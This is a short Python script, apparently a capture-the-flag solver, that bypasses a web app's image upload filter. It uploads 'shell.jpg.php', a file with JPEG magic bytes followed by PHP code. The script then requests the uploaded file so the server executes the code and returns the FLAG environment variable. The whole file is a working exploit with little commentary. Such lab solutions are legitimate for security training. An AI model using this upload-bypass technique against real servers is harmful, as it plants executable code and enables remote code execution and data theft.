import re, sys, urllib.request, uuid
base = sys.argv[1].rstrip('/')
# upload filter only checks that '.jpg' appears in the name and the first two bytes are FF D8
name = "shell.jpg.php"
content = b"\xff\xd8<?php echo getenv('FLAG'); ?>"
b = uuid.uuid4().hex
body = (f"--{b}\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"{name}\"\r\n"
        f"Content-Type: image/jpeg\r\n\r\n").encode() + content + f"\r\n--{b}\r\nContent-Disposition: form-data; name=\"submit\"\r\n\r\nUpload Image\r\n--{b}--\r\n".encode()
req = urllib.request.Request(base + "/index.php", data=body, headers={"Content-Type": f"multipart/form-data; boundary={b}"})
print(re.sub(r"\s+", " ", urllib.request.urlopen(req).read().decode())[-200:])
txt = urllib.request.urlopen(base + "/upload/" + name).read().decode("latin-1")
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt)
sys.exit(0 if m else 1)
